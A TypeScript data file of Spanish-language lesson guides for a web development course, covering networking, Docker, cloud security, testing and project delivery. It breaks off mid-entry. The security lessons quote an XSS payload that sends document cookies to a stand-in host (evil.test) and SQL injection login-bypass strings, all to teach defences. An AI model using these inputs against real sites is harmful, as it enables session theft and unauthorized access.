import { LessonDeepGuide } from './deepGuidesTypes';

/**
 * 35 unique, hand-crafted deep guides completing 100% of the Essential Core Track:
 * - 4.2 Redes Web (6)
 * - 4.3 Sistemas Operativos y Docker (6)
 * - 4.4 Cloud y AppSec (5)
 * - 5.1 QA y Testing (5)
 * - 5.6 Proyecto Final Integrador (5)
 * - 6.1 Comunicación y Code Reviews (4)
 * - 6.4 Ética, Negocio y Empleabilidad (4)
 */
export const DEEP_GUIDES_CORE_REMAINDER: Record<string, LessonDeepGuide> = {
  // === 4.2 Redes Web (6/6) ===
  'm42-l1-ip-redes-locales': {
    lessonId: 'm42-l1-ip-redes-locales',
    moduleCode: '4.2',
    plainLanguage:
      'Una dirección IP privada (`192.168.x.x`, `10.x.x.x`) es como el número de extensión interno de una oficina: sirve para hablar entre escritorios del mismo edificio, pero nadie desde la calle puede marcarla sin pasar por el conmutador (tu router con IP pública y NAT).',
    underTheHood:
      'Los rangos RFC 1918 (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`) no son enrutables en internet público. Cuando tu laptop accede a una web, tu router traduce tu IP privada + puerto local a su IP pública (NAT/PAT) y recuerda la tabla de traducciones para devolver la respuesta a tu equipo exacto.',
    productionCase:
      'En producción, tu base de datos PostgreSQL vive en una subred privada (`10.0.2.15`) sin IP pública, inaccesible desde internet; únicamente tu servidor API en la misma red privada puede conectarse a ella.',
    whyItBreaks:
      'Compartir `http://localhost:3000` o `http://192.168.1.15:3000` con un cliente externo siempre falla porque apunta a su propia máquina o a una red privada inalcanzable. Regla práctica: usa PaaS/servidores con IP pública + HTTPS para producción y túneles temporales solo para demos.',
  },

  'm42-l2-dns-agenda': {
    lessonId: 'm42-l2-dns-agenda',
    moduleCode: '4.2',
    plainLanguage:
      'DNS es la agenda telefónica mundial de internet: tú escribes un nombre fácil de recordar (`api.miapp.com`) y el sistema DNS te devuelve la dirección IP real (`203.0.113.45`) a la que tu navegador debe conectarse.',
    underTheHood:
      'El navegador consulta primero su caché local, luego el resolver de tu ISP/1.1.1.1 y, si expiró el **TTL** (*Time To Live*), resuelve jerárquicamente desde servidores raíz hasta los autoritativos de tu dominio. Los registros clave son `A` (IPv4), `AAAA` (IPv6), `CNAME` (alias de otro dominio), `MX` (correo) y `TXT` (verificación/SPF).',
    productionCase:
      'Antes de migrar un servidor a una nueva IP, bajas el TTL del registro `A` a `60` segundos 24 horas antes: así cuando cambias la IP el día de la migración, el tráfico se actualiza en 1 minuto en lugar de quedar repartido 24 horas entre el servidor viejo y el nuevo.',
    whyItBreaks:
      'Ver `NXDOMAIN` (`Could not resolve host`) y reiniciar la base de datos por error cuando el fallo está en un registro DNS faltante o un CNAME mal escrito. Regla práctica: comprueba siempre primero `nslookup` o `dig api.midominio.com` antes de tocar el servidor.',
  },

  'm42-l3-puertos-sockets': {
    lessonId: 'm42-l3-puertos-sockets',
    moduleCode: '4.2',
    plainLanguage:
      'Si la dirección IP es el edificio, el puerto (`80`, `443`, `3000`, `5432`) es el número de oficina dentro de ese edificio: permite que en una misma computadora corran a la vez tu web, tu API y tu base de datos sin mezclar paquetes.',
    underTheHood:
      'Un socket TCP queda identificado por la tupla `(IP origen, puerto origen, IP destino, puerto destino)`. Cuando un proceso hace `listen(3000)` en el sistema operativo, reserva ese puerto en la interfaz; si un segundo proceso intenta escuchar en el mismo puerto, el kernel lo rechaza con `EADDRINUSE`.',
    productionCase:
      'En servidores Linux, tu API escucha internamente en `127.0.0.1:3000` (o `8000`), PostgreSQL en `5432` (cerrado al exterior) y solo el proxy inverso expone públicamente los puertos `80` y `443`.',
    whyItBreaks:
      'Ver `EADDRINUSE` y reiniciar la computadora entera o borrar `node_modules` cuando bastaba localizar el proceso previo. Regla práctica: inspecciona qué PID ocupa el puerto (`lsof -i :3000` o `netstat -ano | findstr 3000`) y cierra solo ese proceso.',
  },

  'm42-l4-http-https-certificados': {
    lessonId: 'm42-l4-http-https-certificados',
    moduleCode: '4.2',
    plainLanguage:
      'HTTP envía tus mensajes como una postal abierta que cualquiera en el Wi-Fi público puede leer; HTTPS (HTTP sobre TLS) mete cada mensaje en una caja fuerte cifrada y verifica con un sello oficial (certificado) que realmente estás hablando con tu banco y no con un impostor.',
    underTheHood:
      'Durante el *TLS Handshake*, el servidor presenta su certificado X.509 firmado por una Autoridad Certificadora (CA como Let\'s Encrypt), el navegador valida dominio y fecha de expiración (`notAfter`), y ambos negocian una clave simétrica efímera (AES-GCM/ChaCha20) para cifrar todo el tráfico siguiente con mínimo costo de CPU.',
    productionCase:
      'Hoy los navegadores marcan `http://` como "No seguro", bloquean APIs como geolocalización/Service Workers sin HTTPS y rechazan la conexión completa (`ERR_CERT_DATE_INVALID`) si un certificado TLS vence sin renovación automática.',
    whyItBreaks:
      'Configurar un certificado manual sin renovación automática ni alerta de vencimiento provoca caídas totales cada 90 días. Regla práctica: automatiza siempre TLS (Caddy, Certbot o PaaS/Cloudflare) y activa redirección HTTP→HTTPS + HSTS.',
  },

  'm42-l5-cors-explicado-facil': {
    lessonId: 'm42-l5-cors-explicado-facil',
    moduleCode: '4.2',
    plainLanguage:
      'CORS es como la lista de invitados en la puerta que hace cumplir el navegador: si una página en `https://app.miweb.com` pide datos a `https://api.miweb.com`, el navegador exige que el servidor responda explícitamente "sí autorizo a `app.miweb.com`".',
    underTheHood:
      'Un *origen* se define por `protocolo + dominio + puerto`. Antes de peticiones con métodos o headers personalizados (`Authorization`, `Content-Type: application/json`), el navegador envía una petición `OPTIONS` (*preflight*). Si tu petición usa cookies (`credentials: "include"`), el estándar prohíbe `Access-Control-Allow-Origin: *` y exige el origen exacto.',
    productionCase:
      'Un clásico de producción: tu API responde `200 OK` en Postman (que no aplica CORS), pero falla en Chrome porque el backend tenía `origin: "*"` junto con `credentials: true` o no respondía `204` al `OPTIONS`.',
    whyItBreaks:
      'Instalar extensiones "Disable CORS" en Chrome solo oculta el problema en tu PC mientras todos tus usuarios siguen bloqueados. Regla práctica: configura CORS en el backend con una lista blanca explícita de orígenes permitidos desde variables de entorno.',
  },

  'm42-l6-diagnostico-red': {
    lessonId: 'm42-l6-diagnostico-red',
    moduleCode: '4.2',
    plainLanguage:
      'Diagnosticar una red caída es como revisar por qué no llega agua al grifo por capas: primero compruebas si hay conexión física/IP (`ping`), luego el camino de saltos (`traceroute`), luego el nombre (`nslookup`/`dig`) y al final la respuesta HTTP exacta (`curl -Iv`).',
    underTheHood:
      'Cada síntoma apunta a una capa distinta: `Could not resolve host` es DNS; `Request timed out` apunta a firewall o ruta cortada; `Connection refused` significa que el paquete llegó al servidor pero ningún proceso escucha en ese puerto TCP; y `HTTP 502/504` indica que el proxy llegó pero tu API detrás falló o tardó demasiado.',
    productionCase:
      'Si `ping` responde en 12 ms pero `curl -Iv https://api.ejemplo.com` da `Connection refused` en 443, sabes en 5 segundos que DNS y red están sanos y el problema está en Nginx/tu servidor caído.',
    whyItBreaks:
      'Cambiar código al azar o reiniciar servidores a ciegas sin correr primero `dig` y `curl -Iv` desperdicia horas en incidentes. Regla práctica: diagnostica siempre de abajo hacia arriba (DNS → conectividad/puerto → TLS → código HTTP).',
  },

  // === 4.3 Sistemas Operativos y Docker (6/6) ===
  'm43-l1-procesos-ram-permisos': {
    lessonId: 'm43-l1-procesos-ram-permisos',
    moduleCode: '4.3',
    plainLanguage:
      'Cada programa que abres es un proceso con un número único (PID) y su propia porción aislada de memoria RAM; el sistema operativo reparte CPU entre ellos y vigila permisos de archivos (`rwx`) para que un programa no invada a otro.',
    underTheHood:
      'Si un proceso consume más RAM de la disponible (por ejemplo, cargando un CSV de 2 GB entero en una lista dentro de un contenedor de 512 MB), el **OOM Killer** del kernel Linux lo mata instantáneamente con señal `SIGKILL` (código de salida `137`) sin dar oportunidad a `try/except`.',
    productionCase:
      'En servidores Linux, `ps aux`, `top`/`htop` y `free -h` te muestran qué PID está saturando CPU o RAM, y `kill -15 <PID>` (`SIGTERM`) le pide cerrarse limpiamente antes de recurrir a `kill -9`.',
    whyItBreaks:
      'Ver `Killed (exit code 137)` y buscar un bug de sintaxis en el código cuando fue falta de RAM, o usar `chmod 777` para arreglar cualquier error de permisos. Regla práctica: procesa archivos grandes en streaming, fija límites de memoria y otorga permisos mínimos (`644` archivos, `755` ejecutables).',
  },

  'm43-l2-bash-linux': {
    lessonId: 'm43-l2-bash-linux',
    moduleCode: '4.3',
    plainLanguage:
      'Bash en Linux funciona como piezas de LEGO que encajas con tuberías (`|`): un comando lee o filtra texto (`grep`), otro cuenta o recorta (`tail`, `wc`, `sort`), y juntos resuelven en 1 segundo tareas que tardarían horas a mano.',
    underTheHood:
      'El operador `|` conecta la salida estándar (`stdout`) del comando izquierdo directamente a la entrada estándar (`stdin`) del derecho en streaming sin crear archivos temporales gigantes. `>` sobrescribe un archivo, `>>` agrega al final y `&&` ejecuta el segundo comando solo si el primero terminó con código `0`.',
    productionCase:
      'En un servidor con un log de 1.8 GB, `grep " 500 " /var/log/api/app.log | tail -n 20` extrae los últimos 20 errores críticos en menos de 1 segundo sin colgar la sesión SSH.',
    whyItBreaks:
      'Usar `>` en lugar de `>>` sobrescribe y borra un archivo de logs o `.gitignore` existente. Regla práctica: prueba tus filtros primero hacia pantalla y usa `>>` cuando quieras añadir sin borrar contenido previo.',
  },

  'm43-l3-powershell-cmd': {
    lessonId: 'm43-l3-powershell-cmd',
    moduleCode: '4.3',
    plainLanguage:
      'PowerShell es la terminal moderna de Windows: a diferencia de Bash (que pasa texto plano entre comandos), PowerShell pasa objetos estructurados con propiedades (`Get-Process | Where-Object CPU -gt 10`), y usa su propia sintaxis para variables de entorno (`$env:VAR`).',
    underTheHood:
      'En Windows PowerShell 5.1 (incluido por defecto en Windows), comandos POSIX como `export`, `rm -rf` o el encadenador `&&` no existen con la misma sintaxis; se usa `$env:NODE_ENV="production"; npm run build` y se verifica `$LASTEXITCODE` para confirmar éxito.',
    productionCase:
      'Cuando un equipo mixto (Windows + macOS + Linux) comparte scripts en `package.json`, escribir `NODE_ENV=production vite build` rompe el entorno de quienes usan Windows; usar `cross-env` o scripts Node garantiza que corra igual en todas las máquinas.',
    whyItBreaks:
      'Copiar comandos de tutoriales Linux (`export`, `&&`, `grep`) directo en PowerShell 5.1 y pensar que Node o Git están mal instalados. Regla práctica: conoce las equivalencias de PowerShell (`$env:`, `Select-String`, `Get-ChildItem`) y escribe scripts de proyecto multiplataforma.',
  },

  'm43-l4-que-es-docker': {
    lessonId: 'm43-l4-que-es-docker',
    moduleCode: '4.3',
    plainLanguage:
      'Un contenedor Docker es como una lonchera sellada que lleva tu aplicación junto con su versión exacta de Python/Node y librerías: elimina el clásico "en mi máquina sí funciona" porque corre idéntico en tu laptop, en CI y en la nube.',
    underTheHood:
      'A diferencia de una máquina virtual (que emula hardware y un sistema operativo entero), Docker comparte el kernel del host aislando procesos con Linux *namespaces* y limitando CPU/RAM con *cgroups*, por eso arranca en segundos. Su sistema de archivos es efímero: todo lo que deba sobrevivir al contenedor debe montarse en un **volumen** (`-v`).',
    productionCase:
      'Al correr PostgreSQL en Docker para desarrollo o staging, montar `-v pgdata:/var/lib/postgresql/data` conserva todas tus tablas cuando actualizas la imagen o reinicias el contenedor.',
    whyItBreaks:
      'Confundir *imagen* (el plano inmutable) con *contenedor* (la instancia en ejecución) u olvidar el volumen en bases de datos y perder todos los datos al recrear el contenedor. Regla práctica: contenedores stateless sin estado interno; datos persistentes siempre en volúmenes o BD gestionada.',
  },

  'm43-l5-dockerfile-compose': {
    lessonId: 'm43-l5-dockerfile-compose',
    moduleCode: '4.3',
    plainLanguage:
      'Un `Dockerfile` es la receta para construir tu imagen capa por capa, y `docker-compose.yml` es el director de orquesta que levanta juntos tu API, PostgreSQL y Redis en una red privada con un solo comando (`docker compose up`).',
    underTheHood:
      'Cada instrucción del `Dockerfile` crea una capa cacheada: si copias primero `package.json` y corres `npm ci` ANTES de `COPY . .`, Docker reutiliza las dependencias instaladas en cada build y compila en segundos. Los *multi-stage builds* descartan compiladores del resultado final y `USER node` evita correr como `root`.',
    productionCase:
      'Pasar de `FROM node:20` + `COPY . .` + `root` a un build multi-stage con `node:20-alpine`, `package*.json` primero y `USER node` reduce la imagen de ~1.1 GB a ~140 MB y baja el tiempo de build en CI de 4 minutos a 15 segundos.',
    whyItBreaks:
      'Poner `COPY . .` antes de instalar dependencias invalida la caché en cada cambio de 1 línea, y olvidar `.dockerignore` copia `node_modules` y `.env` dentro de la imagen. Regla práctica: usa `.dockerignore`, instala dependencias antes de copiar código fuente y nunca corras como `root`.',
  },

  'm43-l6-proxies-inversos-https': {
    lessonId: 'm43-l6-proxies-inversos-https',
    moduleCode: '4.3',
    plainLanguage:
      'Un proxy inverso (Nginx, Caddy, Traefik) es el recepcionista en la entrada del edificio: recibe todas las visitas de internet por HTTPS (puerto 443), comprime respuestas, bloquea abusos y pasa cada petición al servidor interno correcto (`127.0.0.1:3000`).',
    underTheHood:
      'El proxy termina la conexión TLS (*SSL termination*) y abre una nueva conexión HTTP local hacia tu app. Por eso tu API ve `127.0.0.1` como IP de origen a menos que el proxy reenvíe `X-Forwarded-For` y `X-Forwarded-Proto` y tu backend habilite `trust proxy`.',
    productionCase:
      'Sin configurar `X-Forwarded-For` y `app.set("trust proxy", 1)`, tu Rate Limiter cree que los 500 usuarios del sitio comparten la IP `127.0.0.1` y bloquea a todo el mundo con `429 Too Many Requests`.',
    whyItBreaks:
      'Exponer directamente el servidor de desarrollo en el puerto 3000 sin HTTPS ni proxy inverso deja la app lenta y vulnerable. Regla práctica: coloca siempre un proxy inverso delante de tu API y reenvía los encabezados `X-Forwarded-*` correctamente.',
  },

  // === 4.4 Cloud y AppSec (5/5) ===
  'm44-l1-nube-iaas-paas-saas': {
    lessonId: 'm44-l1-nube-iaas-paas-saas',
    moduleCode: '4.4',
    plainLanguage:
      'En la nube eliges cuánto quieres administrar tú: **IaaS** es rentar un local vacío donde instalas luz y plomería (servidores virtuales), **PaaS** es un local listo donde solo traes tu negocio (subes tu repo y corre), y **SaaS** es usar un servicio terminado (Gmail, Stripe).',
    underTheHood:
      'A mayor control (IaaS), mayor responsabilidad operativa: parches del kernel Linux, firewalls, backups, TLS y alta disponibilidad corren por tu cuenta (*Modelo de Responsabilidad Compartida*). En PaaS + BD gestionada, el proveedor automatiza esa base y tú pagas por enfoque en producto.',
    productionCase:
      'Un equipo de 2 devs que gasta 55% de su semana parcheando servidores Linux en IaaS recupera media semana de desarrollo al migrar su API a un PaaS y su PostgreSQL a un servicio gestionado.',
    whyItBreaks:
      'Elegir IaaS crudo para un equipo pequeño "para ahorrar $15/mes" acaba costando cientos de dólares en horas de mantenimiento y caídas evitables. Regla práctica: usa PaaS y servicios gestionados mientras seas un equipo pequeño, y baja a IaaS solo cuando la escala o regulación lo exija.',
  },

  'm44-l2-variables-entorno-claves': {
    lessonId: 'm44-l2-variables-entorno-claves',
    moduleCode: '4.4',
    plainLanguage:
      'Las variables de entorno (`.env`) son como guardar las llaves de tu casa en un llavero aparte en vez de imprimir una foto de la llave en la puerta: tu código lee `process.env.DATABASE_URL` o `os.environ["API_KEY"]` sin guardar ningún secreto dentro de Git.',
    underTheHood:
      'El código fuente es el mismo en desarrollo, staging y producción; lo único que cambia entre entornos son las variables inyectadas al proceso al arrancar (práctica #3 de *12-Factor App*). Si un secreto toca un commit público en GitHub, bots automatizados lo detectan y explotan en segundos aunque lo borres en el siguiente commit.',
    productionCase:
      'Subir una `API_KEY` de pago a un repo público puede generar miles de dólares en cargos en pocas horas. La única respuesta válida es revocar y rotar la clave inmediatamente en el proveedor, nunca solo borrar la línea en Git.',
    whyItBreaks:
      'Poner llaves reales en el frontend (`VITE_SECRET_KEY`) pensando que están ocultas: todo lo que va al bundle del navegador es público. Regla práctica: secretos SOLO en el servidor, `.env` siempre en `.gitignore`, `.env.example` documentado y rotación inmediata ante cualquier fuga.',
  },

  'm44-l3-inyeccion-sql': {
    lessonId: 'm44-l3-inyeccion-sql',
    moduleCode: '4.4',
    plainLanguage:
      'La Inyección SQL ocurre cuando pegas texto escrito por un usuario directamente dentro de un comando SQL: el atacante escribe comillas y palabras SQL (`\' OR \'1\'=\'1`) y convierte sus datos en instrucciones que tu base de datos obedece.',
    underTheHood:
      'Con concatenación (`"WHERE email = \'" + email + "\'"`), el motor SQL parsea todo junto sin saber dónde acaba tu consulta y dónde empieza la entrada externa. Con **consultas parametrizadas** (*prepared statements*: `WHERE email = $1`), el plan SQL se compila primero y el parámetro viaja aparte como dato literal inerte.',
    productionCase:
      'Un formulario de login vulnerable permite entrar como administrador enviando `admin@app.com\' --` sin conocer la contraseña, o extraer toda la tabla de clientes mediante `UNION SELECT`.',
    whyItBreaks:
      'Intentar defenderse filtrando palabras con `.replace("OR", "")` o `maxlength` en HTML siempre puede evadirse. Regla práctica: usa consultas parametrizadas u ORMs seguros en el 100% de tus queries sin excepciones.',
  },

  'm44-l4-xss-validacion': {
    lessonId: 'm44-l4-xss-validacion',
    moduleCode: '4.4',
    plainLanguage:
      'Cross-Site Scripting (XSS) ocurre cuando tu página inserta texto de un usuario como HTML crudo (`innerHTML`): un atacante deja un comentario con código JavaScript oculto y ese código se ejecuta en el navegador de todas las personas que lean el comentario.',
    underTheHood:
      'El script inyectado corre con los mismos permisos que tu sitio: puede leer `localStorage`, modificar el DOM o hacer peticiones autenticadas en nombre de la víctima. Frameworks como React escapan texto automáticamente (`{texto}`), pero `dangerouslySetInnerHTML` o `innerHTML` reabren la vulnerabilidad.',
    productionCase:
      'Un comentario con `<img src=x onerror=fetch("https://evil.test/?c="+document.cookie)>` roba sesiones activas si las cookies no llevan la bandera `HttpOnly`.',
    whyItBreaks:
      'Bloquear solo la etiqueta `<script>` deja abiertos decenas de vectores (`<img onerror>`, `<svg onload>`, `javascript:`). Regla práctica: renderiza siempre texto escapado (`textContent` / JSX normal), usa cookies `HttpOnly` y activa encabezados `Content-Security-Policy` (CSP).',
  },

  'm44-l5-minimo-privilegio': {
    lessonId: 'm44-l5-minimo-privilegio',
    moduleCode: '4.4',
    plainLanguage:
      'El principio de mínimo privilegio significa dar a cada usuario, API y servidor ÚNICAMENTE los permisos estrictamente necesarios para su tarea: iniciar sesión te identifica, pero no te da permiso automático para ver facturas de otros clientes.',
    underTheHood:
      'El fallo #1 del OWASP Top 10 (*Broken Access Control* / IDOR) ocurre cuando un endpoint verifica autenticación (`requireAuth`) pero olvida verificar propiedad del recurso en el servidor (`WHERE id = $1 AND user_id = $2` usando `req.user.id` del token verificado).',
    productionCase:
      'Si `/api/facturas/104` devuelve la factura solo buscando por `id`, cualquier cliente autenticado cambia `104` por `105` en la URL y descarga las facturas privadas de toda la empresa.',
    whyItBreaks:
      'Ocultar botones en el frontend o recibir `user_id` en un parámetro enviado por el cliente no impide que un atacante llame directo a la API. Regla práctica: valida SIEMPRE autorización y propiedad del recurso en el servidor usando la identidad de la sesión verificada.',
  },

  // === 5.1 QA y Testing (5/5) ===
  'm51-l1-casos-prueba': {
    lessonId: 'm51-l1-casos-prueba',
    moduleCode: '5.1',
    plainLanguage:
      'Probar software no es solo verificar el camino feliz donde el usuario hace todo bien; es diseñar casos de prueba en los *valores límite* (justo antes, justo en y justo después de la frontera) donde viven casi todos los bugs reales.',
    underTheHood:
      'Las técnicas de *partición de equivalencia* y *análisis de valores límite* reducen cientos de pruebas redundantes a los puntos críticos exactos: para una regla `18 <= edad <= 120`, los valores que revelan bugs son `17`, `18`, `120`, `121`, negativos, `0`, `null` y texto `"18"`.',
    productionCase:
      'En un filtro de mayoría de edad (`esMayorDeEdad`), probar `17` (`false`), `18` (`true`), `-5` (`false`) y `"18"` (`false`) atrapa tanto errores `>` vs `>=` como coerciones implícitas de tipo en JavaScript.',
    whyItBreaks:
      'Probar solo con `edad = 25` deja pasar bugs de frontera y tipos inválidos directo a producción. Regla práctica: por cada regla que escribas, prueba al menos 1 caso normal, 2 valores límite y 1 entrada inválida o vacía.',
  },

  'm51-l2-reportar-bugs': {
    lessonId: 'm51-l2-reportar-bugs',
    moduleCode: '5.1',
    plainLanguage:
      'Un buen reporte de bug es como darle al mecánico el ruido exacto y en qué velocidad ocurre en vez de decirle "el auto anda raro": ahorra horas de adivinanzas y permite arreglar el fallo a la primera.',
    underTheHood:
      'Un reporte reproducible contiene 4 elementos mínimos: entorno/versión, pasos exactos numerados para reproducirlo, resultado esperado y resultado actual (con log, código HTTP o captura). Sin reproducibilidad, el desarrollador no puede verificar ni escribir un test de regresión.',
    productionCase:
      'Comparar "El pago no sirve" (2 horas preguntando qué pasó) frente a "En `/checkout`, aplicando cupón de 100% en pedido de $50 → esperado: total $0 y 200 OK; actual: HTTP 500 `division by zero`" (arreglado en 10 minutos).',
    whyItBreaks:
      'Reportar opiniones ("está lento", "se rompió") sin pasos ni datos concretos hace que el ticket rebote días enteros como "no reproducible". Regla práctica: incluye siempre Pasos, Esperado, Actual y Evidencia.',
  },

  'm51-l3-pruebas-unitarias': {
    lessonId: 'm51-l3-pruebas-unitarias',
    moduleCode: '5.1',
    plainLanguage:
      'Una prueba unitaria es un guardián automático diminuto que verifica una sola función pura en milisegundos siguiendo 3 pasos claros: **Arrange** (preparas datos), **Act** (ejecutas la función) y **Assert** (compruebas el resultado exacto).',
    underTheHood:
      'Al no depender de red, reloj ni base de datos real, cientos de pruebas unitarias corren en menos de 1 segundo en cada commit. Si meses después un refactor rompe un cálculo de impuestos (`calcularIva(19.99)`), el test falla en rojo al instante antes de llegar a producción.',
    productionCase:
      'En un módulo de facturación, testear `calcularIva(100) === 16`, `calcularIva(19.99, 0.16) === 3.2` y `calcularIva(-50) === 0` protege contra errores de redondeo flotante (`3.1984`) en cada despliegue futuro.',
    whyItBreaks:
      'Escribir pruebas acopladas a detalles internos privados (en vez de entradas y salidas) hace que fallen cada vez que refactorizas aunque el código esté bien. Regla práctica: testea el comportamiento observable con estructura AAA y funciones puras deterministas.',
  },

  'm51-l4-integracion-e2e': {
    lessonId: 'm51-l4-integracion-e2e',
    moduleCode: '5.1',
    plainLanguage:
      'Las pruebas unitarias comprueban que cada pieza funciona sola; las pruebas de integración y End-to-End (E2E) comprueban que todas las piezas conectadas (navegador → API → base de datos) completan el viaje real del usuario de principio a fin.',
    underTheHood:
      'Una prueba de integración verifica contratos reales (ej. tu endpoint REST escribiendo en una BD de pruebas); una prueba E2E (Playwright/Cypress) abre un navegador real, hace clic en el flujo completo (`carrito → pago → confirmación`) y confirma que la pantalla y el servidor se entienden bien.',
    productionCase:
      'Todas tus funciones unitarias pueden pasar en verde y aun así romperse el checkout porque el frontend envía `total_usd` y el backend esperaba `amount`. Un solo test de integración/E2E del flujo crítico detecta esa ruptura antes del deploy.',
    whyItBreaks:
      'Intentar cubrir el 100% de la app con tests E2E hace que la suite tarde 40 minutos y sea frágil (*flaky*). Regla práctica: sigue la pirámide/trofeo de testing — muchos unitarios rápidos, varios de integración en APIs y pocos E2E enfocados en flujos críticos de negocio.',
  },

  'm51-l5-que-automatizar-primero': {
    lessonId: 'm51-l5-que-automatizar-primero',
    moduleCode: '5.1',
    plainLanguage:
      'Cuando tienes tiempo limitado, no empiezas automatizando pruebas sobre el color del pie de página: automatizas primero los flujos donde un bug cuesta dinero, seguridad o confianza (login, pagos, cálculos, permisos) y los corres automáticamente en CI.',
    underTheHood:
      'Un pipeline de Integración Continua (GitHub Actions) ejecuta `lint`, `tsc`, tests unitarios y build en cada Pull Request: actúa como un portero automático que impide mergear código roto a `main` sin depender de que alguien "se acuerde" de correr pruebas en local.',
    productionCase:
      'Si tu suite de CI prioriza pruebas críticas rápidas (`auth` 80 ms, `pago` 300 ms) al inicio del pipeline, el equipo recibe feedback en segundos (*fail fast*) en lugar de esperar 15 minutos por pruebas cosméticas.',
    whyItBreaks:
      'No automatizar nada "hasta tener 100% de cobertura" deja el proyecto con 0% de protección durante meses. Regla práctica: configura CI desde la semana 1 con 5–10 pruebas sobre tus flujos más críticos y agrega un test de regresión cada vez que arregles un bug.',
  },

  // === 5.6 Proyecto Final Integrador (5/5) ===
  'm56-p1-idea-mvp': {
    lessonId: 'm56-p1-idea-mvp',
    moduleCode: '5.6',
    plainLanguage:
      'Un gran proyecto final de portafolio no es clonar una app gigante a medias, sino elegir un problema real acotado y entregarlo completo de punta a punta: funcionando en vivo, limpio y explicable en 2 minutos.',
    underTheHood:
      'Definir un MVP vertical significa atravesar todas las capas reales (UI + API + BD + autenticación + pruebas + despliegue) sobre 1 flujo central completo, en lugar de construir 15 pantallas estáticas sin backend.',
    productionCase:
      'En entrevistas técnicas, un gestor de inventario o reservas acotado con URL pública HTTPS, tests pasando y 1 ADR técnico impresiona mucho más que un repositorio incompleto de 40 archivos copiados de un tutorial.',
    whyItBreaks:
      'Querer incluir chat en tiempo real, app móvil, IA y pagos en 3 semanas garantiza dejar todo a medias. Regla práctica: define 3 funciones Must-Have verificables y congela el alcance hasta tener el primer despliegue en vivo.',
  },

  'm56-p2-diseno-modelo-datos': {
    lessonId: 'm56-p2-diseno-modelo-datos',
    moduleCode: '5.6',
    plainLanguage:
      'Antes de escribir tu primer endpoint, dibuja tus tablas, llaves primarias y llaves foráneas: 30 minutos modelando bien los datos te ahorran días de reescribir el backend después.',
    underTheHood:
      'Un modelo relacional limpio (en 3.ª Forma Normal) evita duplicar datos, usa tablas intermedias para relaciones muchos-a-muchos (como `pedido_items`) y guarda valores históricos críticos (como `precio_unitario` al momento de la venta) para que cambiar un precio hoy no altere facturas pasadas.',
    productionCase:
      'Guardar productos como texto `"Teclado:2,Mouse:1"` dentro de `pedidos` impide usar `JOIN`, `SUM` o `FOREIGN KEY`; separarlo en `pedido_items` permite reportes de ventas exactos en una sola consulta SQL.',
    whyItBreaks:
      'Empezar a crear tablas sobre la marcha sin llaves foráneas ni `NOT NULL` genera datos huérfanos e inconsistentes desde la primera semana. Regla práctica: valida tu esquema con 3 consultas SQL reales de tu app antes de programar el frontend.',
  },

  'm56-p3-codigo-api': {
    lessonId: 'm56-p3-codigo-api',
    moduleCode: '5.6',
    plainLanguage:
      'Conectar frontend y backend de forma profesional significa acordar contratos JSON claros y diseñar tu interfaz para los 4 estados reales de internet: cargando, con datos, vacío y con error.',
    underTheHood:
      'Toda petición HTTP puede tardar o fallar (`400`, `401`, `500`, corte de red). Comprobar `res.ok`, deshabilitar botones mientras `isLoading` es `true` y mostrar errores claros del servidor evita pantallas en blanco y envíos duplicados.',
    productionCase:
      'En el checkout de tu proyecto final, si el usuario hace doble clic en "Confirmar", deshabilitar el botón en el frontend + validar idempotencia en el backend evita crear dos pedidos idénticos.',
    whyItBreaks:
      'Programar asumiendo que `fetch` siempre responde `200 OK` en 1 ms hace que tu demo se rompa en vivo ante cualquier error de validación. Regla práctica: prueba cada pantalla desconectando la red o forzando un `400`/`500` desde DevTools.',
  },

  'm56-p4-qa-seguridad': {
    lessonId: 'm56-p4-qa-seguridad',
    moduleCode: '5.6',
    plainLanguage:
      'Antes de publicar tu proyecto al mundo, pásalo por una auditoría rápida de calidad y seguridad: contraseñas hasheadas, variables de entorno fuera de Git, permisos verificados en el servidor y pruebas en verde.',
    underTheHood:
      'Cinco chequeos automáticos y manuales cubren el 80% de los fallos graves: (1) `bcrypt`/`Argon2` para claves, (2) consultas parametrizadas, (3) autorización por `req.user.id` (anti-IDOR), (4) CORS explícito y (5) suite de tests corriendo en CI.',
    productionCase:
      'Un evaluador técnico que abre tu repositorio y encuentra `.env.example`, tests unitarios pasando, manejo limpio de errores y cero secretos en el historial sabe al instante que aplicas estándares de producción.',
    whyItBreaks:
      'Dejar "la seguridad y los tests para después del deploy" significa que nunca se hacen y tu proyecto queda expuesto desde el minuto 1. Regla práctica: ejecuta un checklist de 10 minutos de QA y AppSec antes de compartir tu URL pública.',
  },

  'm56-p5-despliegue-presentacion': {
    lessonId: 'm56-p5-despliegue-presentacion',
    moduleCode: '5.6',
    plainLanguage:
      'Un proyecto no está terminado cuando funciona en `localhost`: está terminado cuando vive en una URL pública HTTPS, pasa un *smoke test* en ventana de incógnito y cualquiera puede entenderlo y levantarlo leyendo tu `README.md`.',
    underTheHood:
      'Al pasar a producción cambian las rutas base (`base` en Vite), las variables de entorno (`VITE_API_URL`, `DATABASE_URL`), los orígenes CORS y la compilación optimizada (`npm run build`). Probar en incógnito garantiza que no dependes de caché ni cookies locales.',
    productionCase:
      'Si olvidas cambiar `http://localhost:3000` por una variable de entorno o configuras mal `base`, tu sitio abre en pantalla en blanco con errores 404; detectarlo con un smoke test en incógnito lo resuelve antes de enviar tu portafolio.',
    whyItBreaks:
      'Publicar sin probar el flujo completo desde cero ni documentar capturas y decisiones en el README desperdicia todo el esfuerzo técnico previo. Regla práctica: clona tu propio repo en una carpeta nueva siguiendo tu README y prueba tu URL pública en incógnito.',
  },

  // === 6.1 Comunicación Técnica y Code Reviews (4/4) ===
  'm61-l1-pedir-ayuda-ingeniero': {
    lessonId: 'm61-l1-pedir-ayuda-ingeniero',
    moduleCode: '6.1',
    plainLanguage:
      'Pedir ayuda como ingeniero no es escribir "Hola, no me sirve esto", sino entregar un paquete limpio de 4 líneas: qué intentabas lograr, el error exacto, qué ya probaste y tu pregunta concreta.',
    underTheHood:
      'Un reporte bien preparado elimina 4–5 turnos de preguntas aclaratorias en el chat, respeta el tiempo de concentración del equipo y suele activar el "efecto patito de goma" donde tú mismo encuentras la solución al ordenar los hechos.',
    productionCase:
      'Un mensaje con el código HTTP `401`, el header enviado y la confirmación de que `.env` está cargado recibe respuesta en 3 minutos; un "no funciona el login" puede quedarse 2 horas sin respuesta.',
    whyItBreaks:
